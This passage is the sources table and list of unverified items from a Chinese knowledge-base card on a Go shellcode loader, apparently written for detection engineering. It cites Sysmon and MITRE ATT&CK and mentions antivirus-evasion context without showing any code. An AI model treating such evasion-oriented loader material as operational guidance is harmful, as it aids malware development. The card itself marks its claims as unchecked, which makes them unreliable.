| Sysmon 事件与字段说明、Sysmon 模块化检测配置 | Microsoft；olafhartong | <https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon>、<https://github.com/olafhartong/sysmon-modular> | 以库内 [Sysmon 日志采集 README](../../../Sysmon日志采集/README.md) 与 [模块化 Sysmon 检测配置](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md) 归档版本为准 | 2026-12-22 | Sysmon 使用条款；配置仓库 MIT（以原站与库内来源说明为准） |
| MITRE ATT&CK：T1620 Reflective Code Loading、T1027 Obfuscated Files or Information（及家族对照 T1055、T1106） | The MITRE Corporation | <https://attack.mitre.org/techniques/T1620/>、<https://attack.mitre.org/techniques/T1027/>、<https://attack.mitre.org/techniques/T1055/>、<https://attack.mitre.org/techniques/T1106/> | 在线文档，2026-12-22 取得 | 2026-12-22 | CC BY-SA 4.0（编号与名称仅作出处标注） |
| Go Shellcode 加载器（本卡） | 本项目（WorkBuddy 补写） | 库内 `知识库/检测响应/免杀与终端规避/代码卡/loader/GoShellcode加载器.md` | R-C2X-D02 口径，卡内 Go 源码为原创 | 2026-12-22 | 项目补写，MIT |

未核实项：`go1.xx` 各版本在 Windows PE 中存放构建 ID 的具体节/资源形式与清空后的读取表现；Go 1.22+ 在 `CGO_ENABLED=0` 下的准确体积区间、节区清单与导入函数集合；`Microsoft-Windows-Kernel-Process` 线程创建事件的精确事件号与字段；Sysmon 1/3/7/25 与 `malfind`/`vadinfo` 对本卡 3 字节测试桩的实际命中情况；本卡源码未交叉编译、未运行，证据状态为「文档核对」，相关检测规则映射写卡时回填。
